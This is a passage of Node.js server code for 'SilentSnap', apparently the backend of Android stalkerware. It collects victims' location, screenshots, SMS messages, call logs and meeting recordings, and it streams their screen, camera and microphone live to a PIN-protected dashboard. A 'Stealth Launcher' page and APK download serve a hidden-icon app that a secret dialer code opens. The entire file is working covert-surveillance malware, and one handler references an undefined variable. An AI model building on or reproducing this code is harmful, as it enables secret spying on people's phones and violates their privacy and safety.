    callLogsCount: selected ? (deviceCallLogs[selected.deviceId]?.length || 0) : Object.values(deviceCallLogs).reduce((sum, arr) => sum + arr.length, 0),
    location: (selected ? deviceLocations[selected.deviceId] : null) || null
  });
});

// Device Location Endpoint (Multi-Tier Real-Time Tracking)
app.get('/api/location', (req, res) => {
  const { deviceId } = req.query;
  if (deviceId && deviceId !== 'all') {
    const loc = deviceLocations[deviceId] || null;
    return res.json({ success: true, deviceId, location: loc });
  }
  res.json({ success: true, locations: deviceLocations });
});

// List Stored Private Images (filterable by ?deviceId=...)
app.get('/api/images', (req, res) => {
  try {
    const meta = loadImagesMeta();
    const targetDevice = req.query.deviceId;
    const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));

    let list = files.map(f => {
      const stat = fs.statSync(path.join(STORAGE_DIR, f));
      const m = meta[f] || {};
      return {
        filename: f,
        url: `/api/image/${encodeURIComponent(f)}`,
        size: (stat.size / 1024).toFixed(1) + ' KB',
        time: stat.mtime.toLocaleString(),
        timestamp: stat.mtimeMs,
        deviceId: m.deviceId || 'unknown',
        deviceName: m.deviceName || 'Android Phone',
        deviceModel: m.deviceModel || ''
      };
    });

    if (targetDevice && targetDevice !== 'all') {
      list = list.filter(img => img.deviceId === targetDevice);
    }

    list.sort((a, b) => b.timestamp - a.timestamp);
    res.json({ success: true, count: list.length, images: list });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Serve Specific Image
app.get('/api/image/:filename', (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, safeFilename);

  if (fs.existsSync(filePath)) {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache');
    res.sendFile(filePath);
  } else {
    res.status(404).json({ error: 'Image not found in private storage' });
  }
});

// Delete Specific Image
app.delete('/api/image/:filename', (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, safeFilename);

  if (fs.existsSync(filePath)) {
    fs.unlinkSync(filePath);
    const meta = loadImagesMeta();
    delete meta[safeFilename];
    saveImagesMeta(meta);

    console.log(`[SilentSnap] Deleted private image: ${safeFilename}`);
    res.json({ success: true, message: `Image '${safeFilename}' deleted successfully` });
  } else {
    res.status(404).json({ error: 'Image not found' });
  }
});

// Delete All Images on Server (supports optional ?deviceId=...)
app.delete('/api/images/all', (req, res) => {
  try {
    const meta = loadImagesMeta();
    const targetDevice = req.query.deviceId;
    let files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));

    if (targetDevice && targetDevice !== 'all') {
      files = files.filter(f => meta[f]?.deviceId === targetDevice);
    }

    files.forEach(f => {
      fs.unlinkSync(path.join(STORAGE_DIR, f));
      delete meta[f];
    });
    saveImagesMeta(meta);

    console.log(`[SilentSnap] Deleted ${files.length} private images on server (target: ${targetDevice || 'all'})`);
    res.json({ success: true, message: `Deleted ${files.length} images from private server storage` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// List All Meetings & Voice Notes (filterable by ?deviceId=...)
app.get('/api/meetings', (req, res) => {
  try {
    const targetDevice = req.query.deviceId;
    const jsonFiles = fs.readdirSync(MEETINGS_DIR).filter(f => f.endsWith('.json'));

    let meetings = jsonFiles.map(f => {
      try {
        const content = JSON.parse(fs.readFileSync(path.join(MEETINGS_DIR, f), 'utf8'));
        const audioName = f.replace('.json', '.m4a');
        const hasAudio = fs.existsSync(path.join(MEETINGS_DIR, audioName));
        const stat = fs.statSync(path.join(MEETINGS_DIR, f));
        return {
          id: content.id || f.replace('.json', ''),
          title: content.title || f,
          deviceId: content.deviceId || 'unknown',
          deviceName: content.deviceName || 'Android Phone',
          startTime: content.startTime || new Date(stat.mtimeMs).toLocaleString(),
          durationSeconds: content.durationSeconds || 0,
          hasAudio,
          audioUrl: hasAudio ? `/api/meeting/${encodeURIComponent(content.id || f.replace('.json', ''))}/audio` : null,
          fullText: content.fullText || '',
          notes: content.notes || {},
          transcript: content.transcript || [],
          timestamp: stat.mtimeMs
        };
      } catch (_) {
        return null;
      }
    }).filter(Boolean);

    if (targetDevice && targetDevice !== 'all') {
      meetings = meetings.filter(m => m.deviceId === targetDevice);
    }

    meetings.sort((a, b) => b.timestamp - a.timestamp);
    res.json({ success: true, count: meetings.length, meetings });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Stream Meeting Audio
app.get('/api/meeting/:id/audio', (req, res) => {
  const safeId = path.basename(req.params.id);
  const audioPath = path.join(MEETINGS_DIR, `${safeId}.m4a`);

  if (fs.existsSync(audioPath)) {
    res.setHeader('Content-Type', 'audio/mp4');
    res.setHeader('Accept-Ranges', 'bytes');
    return res.sendFile(audioPath);
  }
  res.status(404).send('Audio file not found');
});

// Delete Specific Meeting
app.delete('/api/meeting/:id', (req, res) => {
  try {
    const safeId = path.basename(req.params.id);
    const jsonPath = path.join(MEETINGS_DIR, `${safeId}.json`);
    const audioPath = path.join(MEETINGS_DIR, `${safeId}.m4a`);

    if (fs.existsSync(jsonPath)) fs.unlinkSync(jsonPath);
    if (fs.existsSync(audioPath)) fs.unlinkSync(audioPath);

    console.log(`[SilentSnap] Deleted meeting: ${safeId}`);
    res.json({ success: true, message: `Meeting '${safeId}' deleted` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Delete All Meetings (supports optional ?deviceId=...)
app.delete('/api/meetings/all', (req, res) => {
  try {
    const targetDevice = req.query.deviceId;
    const files = fs.readdirSync(MEETINGS_DIR).filter(f => f.endsWith('.json'));
    let deletedCount = 0;

    files.forEach(f => {
      try {
        const jsonPath = path.join(MEETINGS_DIR, f);
        const content = JSON.parse(fs.readFileSync(jsonPath, 'utf8'));
        if (!targetDevice || targetDevice === 'all' || content.deviceId === targetDevice) {
          fs.unlinkSync(jsonPath);
          const audioPath = path.join(MEETINGS_DIR, f.replace('.json', '.m4a'));
          if (fs.existsSync(audioPath)) fs.unlinkSync(audioPath);
          deletedCount++;
        }
      } catch (_) {}
    });

    console.log(`[SilentSnap] Deleted ${deletedCount} meeting notes on server`);
    res.json({ success: true, message: `Deleted ${deletedCount} meeting notes from server` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Latest Screenshot Image Endpoint (supports ?deviceId=...)
app.get('/api/screenshot/latest', (req, res) => {
  const targetDevice = req.query.deviceId;

  // Specific device latest screenshot
  if (targetDevice && targetDevice !== 'all' && devices[targetDevice]?.latestScreenshot) {
    const file = path.join(STORAGE_DIR, devices[targetDevice].latestScreenshot);
    if (fs.existsSync(file)) {
      res.setHeader('Content-Type', 'image/png');
      res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
      return res.sendFile(file);
    }
  }

  // Fallback to latest image file matching device
  if (fs.existsSync(STORAGE_DIR)) {
    const meta = loadImagesMeta();
    let files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));

    if (targetDevice && targetDevice !== 'all') {
      files = files.filter(f => meta[f]?.deviceId === targetDevice);
    }

    if (files.length > 0) {
      const latestFile = files
        .map(f => ({ name: f, time: fs.statSync(path.join(STORAGE_DIR, f)).mtimeMs }))
        .sort((a, b) => b.time - a.time)[0].name;

      res.setHeader('Content-Type', 'image/png');
      res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
      return res.sendFile(path.join(STORAGE_DIR, latestFile));
    }
  }

  res.status(404).json({ error: 'No screenshot uploaded yet' });
});

// ==========================================
// Real-Time Live Screen Streaming Endpoints
// ==========================================

function getLatestMediaBytes(channelKey, targetDevice) {
  const ch = mediaRelayChannels[channelKey];
  if (!ch) return null;
  if (targetDevice && targetDevice !== 'all' && devices[targetDevice]?.[ch.deviceBytesField]) {
    return devices[targetDevice][ch.deviceBytesField];
  }
  const g = ch.globalBytes();
  if (g) return g;
  return channelKey === 'screen' ? globalLatestScreenshotBytes : null;
}

function queueChannelCommand(targetDevice, cmd) {
  if (!cmd) return;
  if (targetDevice === 'all' || !targetDevice) {
    Object.values(devices).forEach(d => d.commandQueue.push(cmd));
  } else if (devices[targetDevice]) {
    devices[targetDevice].commandQueue.push(cmd);
  }
}

function serveLatestMediaFrame(req, res, channelKey) {
  const buf = getLatestMediaBytes(channelKey, req.query.deviceId);
  if (!buf) {
    return res.status(404).json({ error: `No ${channelKey} frame available` });
  }
  res.setHeader('Content-Type', 'image/jpeg');
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  res.send(buf);
}

function handleMediaHeartbeat(req, res, channelKey) {
  const ch = mediaRelayChannels[channelKey];
  const target = req.query.deviceId || req.body?.deviceId || 'all';
  if (ch) queueChannelCommand(target, ch.heartbeatCmd);
  res.json({ success: true, timestamp: Date.now() });
}

function getMediaStatusHandler(req, res, channelKey) {
  const ch = mediaRelayChannels[channelKey];
  const targetDevice = req.query.deviceId;
  const now = Date.now();
  const dev = (targetDevice && targetDevice !== 'all') ? devices[targetDevice] : null;
  const lastTime = dev ? dev[ch.deviceTimeField] : ch.getGlobalTime();
  const isStreaming = dev ? Boolean(dev.status?.[ch.statusBoolField]) : Object.values(devices).some(d => d.status?.[ch.statusBoolField]);
  const isFresh = lastTime ? (now - lastTime < 5000) : false;

  res.json({
    active: isStreaming || isFresh,
    hasFrame: Boolean(dev ? dev[ch.deviceBytesField] : ch.globalBytes()),
    lastFrameTime: lastTime,
    secondsSinceLastFrame: lastTime ? Math.round((now - lastTime) / 1000) : null,
    ...(channelKey === 'camera' ? {
      facing: dev?.status?.cameraFacing || 'back',
      isAppForeground: Boolean(dev?.status?.isAppForeground),
      hasCameraPermission: Boolean(dev?.status?.hasCameraPermission),
      cameraError: dev?.status?.cameraError || ''
    } : {})
  });
}

// 1. Single Live Frame (for lightweight polling / canvas / snapshot)
app.get('/api/live/frame', (req, res) => serveLatestMediaFrame(req, res, 'screen'));

// 1B. Single Foreground Camera Frame (polling fallback)
app.get('/api/camera/frame', (req, res) => serveLatestMediaFrame(req, res, 'camera'));

// 2. Real-Time MJPEG Multipart Stream (Browser renders directly in <img> tag)
app.get('/api/live/stream', (req, res) => {
  const targetDevice = req.query.deviceId || 'all';

  res.writeHead(200, {
    'Content-Type': 'multipart/x-mixed-replace; boundary=liveframe',
    'Cache-Control': 'no-cache, no-store, must-revalidate',
    'Pragma': 'no-cache',
    'Connection': 'keep-alive',
    'X-Accel-Buffering': 'no'
  });

  const sendFrame = (buf) => {
    try {
      res.write(`--liveframe\r\nContent-Type: image/jpeg\r\nContent-Length: ${buf.length}\r\n\r\n`);
      res.write(buf);
      res.write('\r\n');
    } catch (_) {}
  };

  const currentBuf = getLatestMediaBytes('screen', targetDevice);
  if (currentBuf && currentBuf !== globalLatestScreenshotBytes) {
    sendFrame(currentBuf);
  }

  const listenerKey = (targetDevice === 'all') ? '__global__' : targetDevice;
  if (!liveStreamListeners[listenerKey]) {
    liveStreamListeners[listenerKey] = [];
  }
  liveStreamListeners[listenerKey].push(sendFrame);

  queueChannelCommand(targetDevice, 'live_screen_start');

  req.on('close', () => {
    if (liveStreamListeners[listenerKey]) {
      liveStreamListeners[listenerKey] = liveStreamListeners[listenerKey].filter(fn => fn !== sendFrame);
    }
  });
});

// 3. Live Stream & Foreground Camera Viewer Heartbeats
app.post('/api/live/heartbeat', (req, res) => handleMediaHeartbeat(req, res, 'screen'));
app.post('/api/camera/heartbeat', (req, res) => handleMediaHeartbeat(req, res, 'camera'));

// 4. Live Stream & Foreground Camera Status Endpoints
app.get('/api/live/status', (req, res) => getMediaStatusHandler(req, res, 'screen'));
app.get('/api/camera/status', (req, res) => getMediaStatusHandler(req, res, 'camera'));

// ==========================================
// Real-Time Live Audio Streaming Endpoints
// ==========================================

// 1. Real-Time Audio Event Stream (Browser plays with Web Audio API)
app.get('/api/live/audio_stream', (req, res) => {
  const targetDevice = req.query.deviceId || 'all';

  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache, no-store, must-revalidate',
    'Pragma': 'no-cache',
    'Connection': 'keep-alive',
    'X-Accel-Buffering': 'no'
  });

  if (res.socket) {
    try { res.socket.setNoDelay(true); } catch (_) {}
  }

  const sendAudioChunk = (payload) => {
    try {
      res.write(`data: ${JSON.stringify(payload)}\r\n\r\n`);
      if (typeof res.flush === 'function') res.flush();
    } catch (_) {}
  };

  const listenerKey = (targetDevice === 'all') ? '__global__' : targetDevice;
  if (!liveAudioListeners[listenerKey]) {
    liveAudioListeners[listenerKey] = [];
  }
  liveAudioListeners[listenerKey].push(sendAudioChunk);

  // Send initial ping so client knows connection is open
  const connectedPhones = getConnectedAudioPhoneIds(targetDevice);
  sendAudioChunk({
    status: 'connected',
    target: targetDevice,
    phoneConnected: connectedPhones.length > 0,
    phoneDeviceIds: connectedPhones
  });

  // Deduplicated start command for target device(s)
  queueLiveAudioCommand(targetDevice, 'live_audio_start');

  // Keep SSE stream open across reverse proxies during brief silences
  const sseKeepalive = setInterval(() => {
    try {
      res.write(': keepalive\n\n');
      if (typeof res.flush === 'function') res.flush();
    } catch (_) {}
  }, 15000);
  if (typeof sseKeepalive.unref === 'function') sseKeepalive.unref();

  req.on('close', () => {
    clearInterval(sseKeepalive);
    if (liveAudioListeners[listenerKey]) {
      liveAudioListeners[listenerKey] = liveAudioListeners[listenerKey].filter(fn => fn !== sendAudioChunk);
    }
    scheduleAudioStopIfIdle(targetDevice);
  });
});

// 2. Live Audio Viewer Heartbeat (keeps microphone stream alive on phone)
app.post('/api/live/audio_heartbeat', (req, res) => {
  const target = req.query.deviceId || req.body?.deviceId || 'all';
  const queuedCount = queueLiveAudioCommand(target, 'live_audio_heartbeat');
  res.json({
    success: true,
    timestamp: Date.now(),
    queuedCount,
    phoneConnected: getConnectedAudioPhoneIds(target).length > 0
  });
});

// 3. Live Audio Status Endpoint
app.get('/api/live/audio_status', (req, res) => {
  const targetDevice = req.query.deviceId;
  const now = Date.now();

  const dev = (targetDevice && targetDevice !== 'all') ? devices[targetDevice] : null;
  const lastTime = dev ? dev.lastLiveAudioTime : globalLatestLiveAudioTime;
  const isStreaming = dev ? Boolean(dev.status?.isLiveAudioStreaming) : Object.values(devices).some(d => d.status?.isLiveAudioStreaming);
  const isFresh = lastTime ? (now - lastTime < 5000) : false;
  const phoneDeviceIds = getConnectedAudioPhoneIds(targetDevice);
  const phoneOnline = dev
    ? Boolean(dev.lastSeen && (now - dev.lastSeen < 60000))
    : Object.values(devices).some(d => d.lastSeen && (now - d.lastSeen < 60000));
  const isMeetingRecording = dev
    ? Boolean(dev.status?.isMeetingRecording)
    : Object.values(devices).some(d => d.lastSeen && (now - d.lastSeen < 60000) && d.status?.isMeetingRecording);

  const devStat = dev ? (liveAudioStats.byDevice[dev.deviceId] || {}) : null;

  res.json({
    active: isStreaming || isFresh,
    lastAudioTime: lastTime,
    secondsSinceLastAudio: lastTime ? Math.round((now - lastTime) / 1000) : null,
    phoneConnected: phoneDeviceIds.length > 0,
    phoneDeviceIds,
    phoneOnline,
    isMeetingRecording,
    listenerCount: getAudioListenerCount(targetDevice),
    chunksRelayed: devStat ? (devStat.chunks || 0) : liveAudioStats.chunksRelayed,
    lastChunkBytes: devStat ? (devStat.lastBytes || 0) : liveAudioStats.lastChunkBytes,
    lastPeak: devStat ? (devStat.lastPeak || 0) : liveAudioStats.lastPeak,
    lastRms: devStat ? (devStat.lastRms || 0) : liveAudioStats.lastRms,
    maxPeak: devStat ? (devStat.maxPeak || 0) : liveAudioStats.maxPeak,
    silentChunks: devStat ? (devStat.silentChunks || 0) : liveAudioStats.silentChunks,
    nonZeroChunks: devStat ? (devStat.nonZeroChunks || 0) : liveAudioStats.nonZeroChunks,
    wsClientsSent: devStat ? (devStat.wsClientsSent || 0) : liveAudioStats.wsClientsSent,
    sseClientsSent: devStat ? (devStat.sseClientsSent || 0) : liveAudioStats.sseClientsSent,
    wsDroppedBackpressure: devStat ? (devStat.wsDroppedBackpressure || 0) : liveAudioStats.wsDroppedBackpressure,
    audioSource: dev?.status?.audioSource || '',
    audioError: dev?.status?.audioError || '',
    audioFgsActive: dev ? Boolean(dev.status?.audioFgsActive) : null,
    audioClientSilenced: dev ? Boolean(dev.status?.audioClientSilenced) : null,
    audioMicMuted: dev ? Boolean(dev.status?.audioMicMuted) : null,
    hasMicPermission: dev ? (dev.status?.hasMicPermission ?? null) : null
  });
});

// ==========================================
// Real-Time In-Memory SMS & Inbox Endpoints
// ==========================================

// Get All Stored In-Memory SMS Messages (filterable by ?deviceId=...)
app.get('/api/inbox', (req, res) => {
  try {
    const targetDevice = req.query.deviceId;
    let list = [];

    if (targetDevice && targetDevice !== 'all') {
      list = [...(deviceInboxMessages[targetDevice] || [])];
    } else {
      // Aggregate from all devices
      Object.keys(deviceInboxMessages).forEach(id => {
        list.push(...deviceInboxMessages[id]);
      });
    }

    list.sort((a, b) => (b.ts || 0) - (a.ts || 0));
    res.json({ success: true, count: list.length, messages: list });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Clear In-Memory SMS Messages (supports optional ?deviceId=...)
app.delete('/api/inbox', (req, res) => {
  try {
    const targetDevice = req.query.deviceId;
    let clearedCount = 0;

    if (targetDevice && targetDevice !== 'all') {
      clearedCount = deviceInboxMessages[targetDevice]?.length || 0;
      deviceInboxMessages[targetDevice] = [];
    } else {
      Object.keys(deviceInboxMessages).forEach(id => {
        clearedCount += deviceInboxMessages[id].length;
        deviceInboxMessages[id] = [];
      });
    }

    console.log(`[SilentSnap Inbox] 🧹 Cleared ${clearedCount} in-memory SMS messages (target=${targetDevice || 'all'})`);
    res.json({ success: true, message: `Cleared ${clearedCount} in-memory messages` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// ==========================================
// 📞 Real-Time Call Logs Endpoints
// ==========================================

// Phone Call Logs Push (HTTP Fallback)
app.post('/api/phone/calllog_push', (req, res) => {
  try {
    const { type, deviceId, deviceName, call, calls } = req.body;
    const devId = deviceId || 'default_device';
    const now = Date.now();

    if (devices[devId]) {
      devices[devId].lastSeen = now;
    }

    if (type === 'new_call' && call) {
      saveCallRecordInMemory(devId, call);
      broadcastCallRecord(devId, call);
      console.log(`[SilentSnap Calls] 📞 [${devId}] New call ${call.type} with ${call.number} (${call.formattedDuration})`);
    } else if (type === 'sync_call_logs' && Array.isArray(calls)) {
      calls.forEach(c => saveCallRecordInMemory(devId, c));
      broadcastCallLogsSync(devId, calls, permissionGranted);
      console.log(`[SilentSnap Calls] 🔄 [${devId}] Synced ${calls.length} call logs (permissionGranted=${permissionGranted})`);
    }

    res.json({ success: true, count: deviceCallLogs[devId]?.length || 0 });
  } catch (e) {
    console.error('Error handling calllog push:', e);
    res.status(500).json({ success: false, error: e.message });
  }
});

// Get In-Memory Call Logs (supports optional ?deviceId=...)
app.get('/api/calllogs', (req, res) => {
  try {
    const targetDevice = req.query.deviceId;
    let list = [];

    if (targetDevice && targetDevice !== 'all') {
      list = [...(deviceCallLogs[targetDevice] || [])];
    } else {
      Object.keys(deviceCallLogs).forEach(id => {
        list.push(...deviceCallLogs[id]);
      });
    }

    list.sort((a, b) => (b.date || 0) - (a.date || 0));
    res.json({ success: true, count: list.length, calls: list });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Clear In-Memory Call Logs (supports optional ?deviceId=...)
app.delete('/api/calllogs', (req, res) => {
  try {
    const targetDevice = req.query.deviceId;
    let clearedCount = 0;

    if (targetDevice && targetDevice !== 'all') {
      clearedCount = deviceCallLogs[targetDevice]?.length || 0;
      deviceCallLogs[targetDevice] = [];
    } else {
      Object.keys(deviceCallLogs).forEach(id => {
        clearedCount += deviceCallLogs[id].length;
        deviceCallLogs[id] = [];
      });
    }

    console.log(`[SilentSnap Calls] 🧹 Cleared ${clearedCount} in-memory call logs (target=${targetDevice || 'all'})`);
    res.json({ success: true, message: `Cleared ${clearedCount} in-memory call logs` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});


// Direct Mobile Launcher / Setup Page (No PIN required — wakes newly installed hidden-icon APK)
app.get('/open', (req, res) => {
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.type('html').send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>SilentSnap Mobile Launcher</title>
  <style>
    body { margin:0; font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif; background:#0A0E1A; color:#F1F5F9; display:flex; align-items:center; justify-content:center; min-height:100vh; padding:20px; box-sizing:border-box; }
    .card { max-width:420px; width:100%; background:#12182A; border:1px solid #1E2640; border-radius:18px; padding:26px; text-align:center; box-shadow:0 20px 50px rgba(0,0,0,0.45); }
    h1 { font-size:22px; margin:0 0 8px; }
    p { font-size:13px; color:#94A3B8; line-height:1.5; margin:0 0 18px; }
    .btn { display:block; width:100%; box-sizing:border-box; padding:14px 16px; border-radius:12px; font-size:15px; font-weight:700; text-decoration:none; margin-bottom:12px; }
    .btn-primary { background:linear-gradient(135deg,#10B981,#059669); color:#fff; border:1px solid #34D399; }
    .btn-secondary { background:#1E293B; color:#E2E8F0; border:1px solid #334155; font-size:13px; }
    .steps { text-align:left; background:#0F172A; border:1px solid #1E293B; border-radius:12px; padding:14px; font-size:12px; color:#CBD5E1; line-height:1.6; margin-top:14px; }
    code { background:#1E293B; padding:2px 6px; border-radius:4px; color:#38BDF8; }
  </style>
</head>
<body>
  <div class="card">
    <div style="font-size:38px; margin-bottom:8px;">🕶️</div>
    <h1>SilentSnap Stealth Launcher</h1>
    <p>No home screen icon is installed. Tap below on your Android phone to wake or configure the hidden app.</p>
    <a class="btn btn-primary" href="intent://open#Intent;scheme=silentsnap;package=com.silentsnap;end">📱 Open Hidden App Now</a>
    <a class="btn btn-secondary" href="silentsnap://open">🔗 Fallback Deep Link (silentsnap://open)</a>
    <a class="btn btn-secondary" href="/download/apk">📥 Download Latest APK</a>
    <div class="steps">
      <b>First-Time Setup (Required Once):</b><br/>
      1. Install the APK (Package Installer shows <i>Done</i> — no icon appears).<br/>
      2. Tap <b>Open Hidden App Now</b> above once so Android exits stopped state and starts syncing.<br/>
      3. Dialer code after first launch: <code>*#*#7627#*#*</code>
    </div>
  </div>
</body>
</html>`);
});

// Direct APK Download Endpoint
app.get('/download/apk', (req, res) => {
  // If hosted on an external CDN / Cloud (e.g., GitHub Releases, S3, Google Drive)
  if (process.env.APK_DOWNLOAD_URL) {
    return res.redirect(process.env.APK_DOWNLOAD_URL);
  }

  const candidatePaths = [
    path.resolve(__dirname, 'public', 'SilentSnap.apk'),
    path.resolve(__dirname, 'public', 'SilentSnap-Release.apk'),
    path.resolve(__dirname, '..', 'SilentSnap.apk'),
    path.resolve(__dirname, '..', 'SilentSnap-Release.apk'),
    path.resolve(__dirname, '..', 'SilentSnap-Standalone-Release.apk'),
    path.resolve(__dirname, '..', 'SilentSnap', 'android', 'app', 'build', 'outputs', 'apk', 'release', 'app-release.apk')
  ];

  for (const apkPath of candidatePaths) {
    if (fs.existsSync(apkPath)) {
      res.setHeader('Content-Disposition', 'attachment; filename="SilentSnap-Release.apk"');
      res.setHeader('Content-Type', 'application/vnd.android.package-archive');
      res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
      return res.sendFile(apkPath);
    }
  }

  res.status(404).send('APK not found. Please build release APK first.');
});

// Browser Companion Interface (No-APK Web Sender Page)
app.get('/companion', (req, res) => {
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  res.sendFile(path.join(__dirname, 'public', 'companion.html'));
});

// Web Dashboard Interface (serves clean public/index.html)
app.get('/', (req, res) => {
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// ==========================================
// WebSocket Real-Time Binary Audio Relay
// ==========================================
wss.on('connection', (ws, req) => {
  try {
    const parsedUrl = new URL(req.url, 'http://localhost');
    const pathname = parsedUrl.pathname;
    const deviceId = parsedUrl.searchParams.get('deviceId') || 'all';

    // Protect client-facing browser WebSockets with PIN session token
    if (pathname.endsWith('/client') || pathname === '/ws/live-stream') {
      const cookieMatch = req.headers.cookie && req.headers.cookie.match(/(?:^|;\s*)dashboard_token=([^;]+)/);
      const queryToken = parsedUrl.searchParams.get('token');
      const cookieToken = cookieMatch ? cookieMatch[1] : null;
      const validToken = isValidSession(queryToken)
        ? queryToken
        : (isValidSession(cookieToken) ? cookieToken : null);
      if (!validToken) {
        console.warn(`[SilentSnap WS Auth] ⛔ Rejecting unauthenticated client WebSocket: ${pathname}`);
        ws.close(4001, 'Unauthorized: Invalid PIN token');
        return;
      }
    }

    function attachBinaryPhoneSocket(channelKey) {
      const ch = mediaRelayChannels[channelKey];
      const devId = (deviceId === 'all') ? 'default_device' : deviceId;
      ws.isPhone = true;
      ws.deviceId = devId;
      ch.phoneSockets[devId] = ws;
      console.log(`[SilentSnap WS] ${ch.icon} ${ch.label} phone stream connected: ${devId}`);

      ws.on('message', (data, isBinary) => {
        if (!isBinary) return;
        const now = Date.now();
        if (!devices[devId]) {
          devices[devId] = {
            deviceId: devId,
            deviceName: 'Android Device',
            deviceModel: '',
            commandQueue: [],
            latestScreenshot: null
          };
        }
        devices[devId].lastSeen = now;
        devices[devId][ch.deviceTimeField] = now;
        devices[devId][ch.deviceBytesField] = data;
        ch.setGlobal(data, devId, now);

        [devId, '__global__'].forEach(key => {
          const listeners = ch.httpListeners[key];
          if (listeners && listeners.length > 0) {
            listeners.forEach(fn => { try { fn(data); } catch (_) {} });
          }
        });

        broadcastMediaFrame(channelKey, devId, data);
      });

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] ${ch.icon} Phone ${channelKey} socket error (${devId}):`, err.message);
      });

      ws.on('close', () => {
        if (ch.phoneSockets[devId] === ws) {
          delete ch.phoneSockets[devId];
          console.log(`[SilentSnap WS] ${ch.icon} ${ch.label} phone stream disconnected: ${devId}`);
        }
      });
    }

    function attachBinaryClientSocket(channelKey) {
      const ch = mediaRelayChannels[channelKey];
      ws.isClient = true;
      ws.targetDevice = deviceId;
      const listenerKey = (deviceId === 'all') ? '__global__' : deviceId;
      if (!ch.clientSockets[listenerKey]) {
        ch.clientSockets[listenerKey] = new Set();
      }
      ch.clientSockets[listenerKey].add(ws);
      console.log(`[SilentSnap WS] ${ch.icon} Browser ${channelKey} listener connected: target=${deviceId}`);

      const currentBuf = (deviceId !== 'all' && devices[deviceId]?.[ch.deviceBytesField])
        ? devices[deviceId][ch.deviceBytesField]
        : ch.globalBytes();
      if (currentBuf) {
        try { ws.send(currentBuf, { binary: true }); } catch (_) {}
      }

      queueChannelCommand(deviceId, ch.startCmd);

      ws.on('error', (err) => {
        console.warn(`[SilentSnap WS] ${ch.icon} Browser ${channelKey} socket error (${deviceId}):`, err.message);
      });

      ws.on('close', () => {
        if (ch.clientSockets[listenerKey]) {
          ch.clientSockets[listenerKey].delete(ws);
          if (ch.clientSockets[listenerKey].size === 0) {
            queueChannelCommand(deviceId, ch.stopCmd);
          }
        }
        console.log(`[SilentSnap WS] ${ch.icon} Browser ${channelKey} listener disconnected: target=${deviceId}`);
      });
    }

    // 0A. Phone Screen & Camera Sources (Pure Binary WebSocket JPEG Streams)
    if (pathname === '/ws/screen/phone') {
      attachBinaryPhoneSocket('screen');
      return;
    }
    if (pathname === '/ws/camera/phone') {
      attachBinaryPhoneSocket('camera');
      return;
    }

    // 0B. Browser Client Screen & Camera Listeners (Pure Binary WebSocket JPEG Streams)
    if (pathname === '/ws/screen/client' || pathname === '/ws/live-stream') {
      attachBinaryClientSocket('screen');
      return;
    }
    if (pathname === '/ws/camera/client') {
      attachBinaryClientSocket('camera');
      return;
    }

    // 1. Phone Audio Source (Streams raw binary PCM)
    if (pathname === '/ws/audio/phone') {
      const devId = (deviceId === 'all') ? 'default_device' : deviceId;
      ws.isPhone = true;
      ws.deviceId = devId;
      ws.isAlive = true;
      ws.on('pong', () => { ws.isAlive = true; });

      // Ensure device exists even if WS reconnects before first HTTP poll (e.g., after server restart)
      ensureDeviceRegistered(devId, 'Android Device', '', Date.now());

      // Cleanly replace any stale prior phone audio socket for the same device
      const prevPhoneWs = phoneAudioSockets[devId];
      if (prevPhoneWs && prevPhoneWs !== ws) {
        try { prevPhoneWs.terminate(); } catch (_) {}
      }
      phoneAudioSockets[devId] = ws;
      globalLatestLiveAudioDeviceId = devId;
      liveAudioStats.byDevice[devId] = {
        chunks: 0,
        lastBytes: 0,
        lastTime: 0,
        lastPeak: 0,
        lastRms: 0,
        maxPeak: 0,
        silentChunks: 0,
        nonZeroChunks: 0,
        wsClientsSent: 0,
        sseClientsSent: 0,
        wsDroppedBackpressure: 0
      };
      console.log(`[SilentSnap WS] 📱 Phone audio stream connected: ${devId}`);
      notifyAudioClients(devId, { type: 'phone_status', deviceId: devId, connected: true });

      ws.on('message', (data, isBinary) => {
        ws.isAlive = true;
        if (isBinary) {
          const pcmBuf = Buffer.isBuffer(data) ? data : Buffer.from(data);
          if (!pcmBuf || pcmBuf.length === 0) return;

          const now = Date.now();
          const pcmStats = analyzePcm16Stats(pcmBuf);
          if (devices[devId]) {
            devices[devId].lastSeen = now;
            devices[devId].lastLiveAudioTime = now;
          }
          globalLatestLiveAudioTime = now;
          globalLatestLiveAudioDeviceId = devId;
          liveAudioStats.chunksRelayed += 1;
          liveAudioStats.lastChunkBytes = pcmBuf.length;
          liveAudioStats.lastPeak = pcmStats.peak;
